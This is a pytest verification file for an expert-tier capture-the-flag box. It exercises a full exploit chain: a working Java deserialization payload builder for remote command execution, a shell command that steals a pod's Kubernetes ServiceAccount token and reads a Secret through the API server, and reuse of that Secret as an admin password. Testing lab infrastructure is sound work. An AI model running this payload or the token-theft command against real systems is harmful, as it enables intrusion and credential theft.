"""Phase 22 verification: cloudbreak-expert-k8sedge -- the Expert tier
of "Cloudbreak Pipeline". Headline techniques: a real Java insecure
deserialization RCE (the app's own SyncTask class, not a brittle
third-party gadget chain like commons-collections -- a faithful, not a
weakened, stand-in for the real-world bug class, since plenty of real
Java deserialization CVEs are in application code, not just a
well-known library's), then stealing the pod's own auto-mounted
default ServiceAccount token to abuse a real, narrowly-scoped
Kubernetes RBAC grant (KubernetesBackend's new k8s_secret_exposure
capability -- a Secret + a single-rule Role + a RoleBinding to the
namespace's own default ServiceAccount).

This box is Kubernetes-only (BoxSpec.kubernetes_only, set whenever a
spec declares k8s_secret_exposure) -- there's no equivalent capability
on DockerBackend at all, since the whole point is attacking a real k8s
API server. Enforced at the API layer with a clean 400, verified here.

The exploit chain needed to build the gadget payload is reconstructed
the same way a real player would: the app's own verbose error handling
(INTENTIONALLY VULNERABLE, same "debug mode left on" trope used
elsewhere in this project) reveals the vulnerable class's name
(SyncTask) and the field that reaches Runtime.exec() (postImportCommand)
directly in its stack-trace response -- enough to reconstruct a
matching class definition and serialize a real malicious instance of
it, with no access to the box's own source needed. This test does
exactly that (a local SyncTask class definition matching what the hint
reveals, built fresh via a disposable eclipse-temurin JDK helper
container), rather than reading the box's own source file.

10 real flags, climbing difficulty: recon (flags 1-2) -> a verbose
deserialization error revealing the vulnerable class (flag 3) -> real
RCE via a crafted SyncTask payload, reading a local proof-of-concept
file (flag 4) -> a second local file, via the same RCE, hinting at the
mounted ServiceAccount token and the k8s Secret it unlocks (flag 5) ->
stealing that token and using it against the real Kubernetes API to
read the granted Secret (flag 6) -> that Secret's own value is also
the Basic-Auth password for a hidden admin console on the same app
(flags 7-8) -> two more local files via the original RCE (flags 9-10).

Real HTTP, a real Java deserialization exploit, a real stolen
ServiceAccount token used against the real Kubernetes API -- no
mocks. Requires the box image already built
(ctf-boxes/cloudbreak-expert-k8sedge:latest), `docker` on PATH (for
the disposable JDK payload-building helper container), and a running
orchestrator reachable at ORCHESTRATOR_TEST_URL with a real Kubernetes
backend configured.
"""
import hashlib
import hmac
import os
import secrets as pysecrets
import subprocess
import tempfile

import pytest
import requests

BASE_URL = os.environ.get("ORCHESTRATOR_TEST_URL", "http://127.0.0.1:9100")
BOX_ID = "cloudbreak-expert-k8sedge"
_TEAM_ID_BASE = pysecrets.randbelow(1_000_000)

# A local reconstruction of the box's own vulnerable gadget class --
# exactly what a real player would rebuild from the app's own stack
# trace (see module docstring), not a copy of the box's real source.
_SYNC_TASK_SRC = """
import java.io.IOException;
import java.io.ObjectInputStream;
import java.io.Serializable;
import java.nio.charset.StandardCharsets;

public class SyncTask implements Serializable {
    private static final long serialVersionUID = 1L;
    String taskName;
    String postImportCommand;

    private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
        in.defaultReadObject();
        if (postImportCommand != null && !postImportCommand.isEmpty()) {
            try {
                Process p = new ProcessBuilder("sh", "-c", postImportCommand)
                    .redirectErrorStream(true)
                    .start();
                p.getInputStream().readAllBytes();
                p.waitFor();
            } catch (Exception e) {
                // best-effort, this reconstruction doesn't need the output
            }
        }
    }
}
"""

_GEN_PAYLOAD_SRC = """
import java.io.*;
import java.util.Base64;

public class GenPayload {
    public static void main(String[] args) throws Exception {
        SyncTask t = new SyncTask();
        t.taskName = "exploit";
        t.postImportCommand = args[0];
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(bos);
        oos.writeObject(t);
        oos.close();
        System.out.println(Base64.getEncoder().encodeToString(bos.toByteArray()));
    }
}
"""


def expected_flag(secret: str, n: int) -> str:
    digest = hmac.new(secret.encode(), f"{BOX_ID}:{n}".encode(), hashlib.sha256).hexdigest()
    return f"HLC{{{digest[:10]}}}"


def _port(inst: dict, container_port: int) -> int:
    for p in inst["ports"]:
        if p["container_port"] == container_port:
            return p["host_port"]
    raise AssertionError(f"no port {container_port} in instance ports: {inst['ports']}")


def _build_payload(command: str) -> bytes:
    """Compiles the reconstructed gadget + a tiny serializer inside a
    disposable eclipse-temurin JDK container (the exact base image
    family the box itself uses, confirmed compatible), returning the
    base64-encoded serialized SyncTask with the given shell command as
    its postImportCommand. No access to the box's own image/source at
    all -- same reconstruction a real player would do after reading
    the class/field names off the app's own verbose error response."""
    with tempfile.TemporaryDirectory() as tmp:
        with open(os.path.join(tmp, "SyncTask.java"), "w") as f:
            f.write(_SYNC_TASK_SRC)
        with open(os.path.join(tmp, "GenPayload.java"), "w") as f:
            f.write(_GEN_PAYLOAD_SRC)
        result = subprocess.run(
            [
                "docker", "run", "--rm", "-v", f"{tmp}:/src", "-w", "/src",
                "eclipse-temurin:17-jdk", "bash", "-c",
                "javac -d /tmp/classes SyncTask.java GenPayload.java && "
                f"java -cp /tmp/classes GenPayload {command!r}",
            ],
            capture_output=True, text=True, timeout=60,
        )
        assert result.returncode == 0, f"payload build failed: {result.stdout!r} {result.stderr!r}"
        b64 = result.stdout.strip()
        assert b64, "payload builder produced no output"
        return b64.encode()


def _sync_import(base: str, payload_b64: bytes, timeout: float = 15.0) -> str:
    r = requests.post(f"{base}/sync/import", data=payload_b64, timeout=timeout)
    return r.text


def _rce(base: str, command: str) -> str:
    """Runs `command` on the target via the real deserialization RCE,
    returning whatever /sync/import's own response text was (the app
    doesn't echo command stdout back to the caller for this endpoint by
    itself -- see _rce_read below for reading a specific file's
    content back through the exploit)."""
    return _sync_import(base, _build_payload(command))


def _rce_read(base: str, *paths: str) -> str:
    """The box's own /sync/import response includes the gadget's last
    captured command output verbatim -- reading one or more local
    files this way is exactly how a real player would pull content off
    the box through the RCE."""
    return _sync_import(base, _build_payload(f"cat {' '.join(paths)}"))


@pytest.fixture
def box_instance():
    team_id = _TEAM_ID_BASE
    secret = pysecrets.token_hex(32)
    r = requests.post(
        f"{BASE_URL}/instances",
        json={"team_id": team_id, "box_id": BOX_ID, "team_secret": secret, "backend": "kubernetes"},
    )
    r.raise_for_status()
    inst = r.json()
    try:
        yield inst, secret
    finally:
        resp = requests.delete(f"{BASE_URL}/instances/{inst['instance_id']}")
        if not resp.ok:
            raise AssertionError(f"teardown failed to destroy instance: {resp.status_code} {resp.text}")


def test_docker_backend_rejected():
    """This box only makes sense against a real Kubernetes API server
    -- DockerBackend has no equivalent capability at all, so the API
    layer must reject it cleanly rather than attempting (and failing
    deep inside the backend) to provision it."""
    r = requests.post(
        f"{BASE_URL}/instances",
        json={"team_id": _TEAM_ID_BASE + 9999, "box_id": BOX_ID, "team_secret": "irrelevant", "backend": "docker"},
    )
    assert r.status_code == 400
    assert "kubernetes" in r.json()["detail"].lower()


def test_full_ten_flag_chain(box_instance):
    inst, secret = box_instance
    host = inst["entry_host"]
    port = _port(inst, 5000)
    base = f"http://{host}:{port}"

    # Flags 1-2: plain recon.
    index = requests.get(f"{base}/", timeout=10).text
    assert expected_flag(secret, 1) in index
    docs = requests.get(f"{base}/docs", timeout=10).text
    assert expected_flag(secret, 2) in docs

    # Flag 3: a deliberately malformed (but validly-base64) body isn't
    # a real serialized object -- the verbose error response reveals
    # the vulnerable class name/field, the actual hint a real player
    # needs.
    garbage_b64 = b"Z2FyYmFnZQ=="
    error_resp = _sync_import(base, garbage_b64)
    assert expected_flag(secret, 3) in error_resp
    assert "SyncTask" in error_resp
    assert "postImportCommand" in error_resp

    # Flag 4: real RCE -- reads a local proof-of-concept file through
    # the deserialization gadget.
    rce_proof = _rce_read(base, "/opt/app/data/rce-proof.txt")
    assert expected_flag(secret, 4) in rce_proof

    # Flag 5: the same RCE, reading the next file -- hints at the
    # mounted ServiceAccount token and the Secret it unlocks.
    ops_notes = _rce_read(base, "/opt/app/data/ops-notes.txt")
    assert expected_flag(secret, 5) in ops_notes
    assert "nimbus-k8s-secrets" in ops_notes

    # Flag 6: steal the pod's own auto-mounted default ServiceAccount
    # token via the SAME RCE, use it against the real Kubernetes API
    # to read the Secret the box's new k8s_secret_exposure capability
    # granted access to.
    steal_cmd = (
        "TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); "
        "NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace); "
        "curl -s --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt "
        '-H "Authorization: Bearer $TOKEN" '
        "https://kubernetes.default.svc/api/v1/namespaces/$NS/secrets/nimbus-k8s-secrets"
    )
    secret_resp = _rce(base, steal_cmd)
    assert '"name": "nimbus-k8s-secrets"' in secret_resp
    import base64
    import json
    # /sync/import's own response is "import accepted: <obj>\n" followed
    # by the gadget's raw captured command output -- everything after
    # that first line is the curl call's own stdout, pure JSON here.
    _, _, raw_json = secret_resp.partition("\n")
    secret_obj = json.loads(raw_json)
    stolen_value = base64.b64decode(secret_obj["data"]["value"]).decode()
    assert stolen_value == expected_flag(secret, 6)

    # Flags 7-8: the stolen Secret's own value doubles as the Basic-Auth
    # password for the app's own admin console.
    admin = requests.get(f"{base}/admin", auth=("admin", stolen_value), timeout=10)
    assert admin.status_code == 200
    assert expected_flag(secret, 7) in admin.text
    admin_ops = requests.get(f"{base}/admin/ops", auth=("admin", stolen_value), timeout=10)
    assert admin_ops.status_code == 200
    assert expected_flag(secret, 8) in admin_ops.text

    # The gate actually gates -- a wrong password is denied.
    denied = requests.get(f"{base}/admin", auth=("admin", "definitely-wrong"), timeout=10)
    assert denied.status_code == 401

    # Flags 9-10: two more local files via the original RCE.
    final = _rce_read(base, "/opt/app/data/decommission-notes.txt", "/opt/app/data/compromise-complete.txt")
    assert expected_flag(secret, 9) in final
    assert expected_flag(secret, 10) in final


def test_idempotent_create(box_instance):
    inst, secret = box_instance
    r = requests.post(
        f"{BASE_URL}/instances",
        json={
            "team_id": inst["team_id"], "box_id": BOX_ID, "team_secret": "a-different-secret-must-be-ignored",
            "backend": "kubernetes",
        },
    )
    r.raise_for_status()
    assert r.json()["instance_id"] == inst["instance_id"]


def test_cross_team_flag_isolation(box_instance):
    inst, secret = box_instance
    team_id_b = inst["team_id"] + 1000
    secret_b = pysecrets.token_hex(32)
    r = requests.post(
        f"{BASE_URL}/instances",
        json={"team_id": team_id_b, "box_id": BOX_ID, "team_secret": secret_b, "backend": "kubernetes"},
    )
    r.raise_for_status()
    inst_b = r.json()
    try:
        host_a, port_a = inst["entry_host"], _port(inst, 5000)
        host_b, port_b = inst_b["entry_host"], _port(inst_b, 5000)
        index_a = requests.get(f"http://{host_a}:{port_a}/", timeout=10).text
        index_b = requests.get(f"http://{host_b}:{port_b}/", timeout=10).text
        assert expected_flag(secret, 1) in index_a
        assert expected_flag(secret_b, 1) in index_b
        assert expected_flag(secret, 1) != expected_flag(secret_b, 1)
        assert expected_flag(secret, 1) not in index_b
    finally:
        resp = requests.delete(f"{BASE_URL}/instances/{inst_b['instance_id']}")
        if not resp.ok:
            raise AssertionError(f"teardown failed to destroy instance: {resp.status_code} {resp.text}")
